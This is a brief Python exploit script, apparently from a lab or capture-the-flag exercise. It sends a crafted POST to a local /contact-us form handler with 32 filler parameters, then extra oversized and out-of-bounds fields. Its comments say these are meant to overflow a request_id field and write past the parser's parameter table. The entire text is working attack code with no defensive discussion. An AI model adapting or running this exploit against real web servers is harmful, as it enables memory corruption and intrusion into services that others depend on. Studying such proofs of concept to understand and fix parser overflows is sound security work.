import socket, time, sys

HOST="127.0.0.1"; PORT=int(sys.argv[1]) if len(sys.argv)>1 else 9001
def post(body):
    raw=(b"POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: "+str(len(body)).encode()+b"\r\nConnection: close\r\n\r\n"+body)
    s=socket.create_connection((HOST,PORT),5); s.sendall(raw)
    s.settimeout(2)
    data=b""
    try:
        while True:
            c=s.recv(4096)
            if not c: break
            data+=c
    except socket.timeout: pass
    s.close()
    return data

# 32 fills + 3 OOB
parts=[b"email=ok"]
for i in range(1,32):
    parts.append(("p%d=v"%i).encode())
# 33rd: key long (>=24) to overflow request_id; no '=' so value NULL (counts zero)
parts.append(b"A"*24)
# 34th: key B, value C
parts.append(b"BBBB=CCCC")
# 35th: key D, value E
parts.append(b"DDDD=EEEE")
body=b"&".join(parts)
print("params:", body.count(b"&")+1, "len", len(body))
resp=post(body)
print(resp[:300])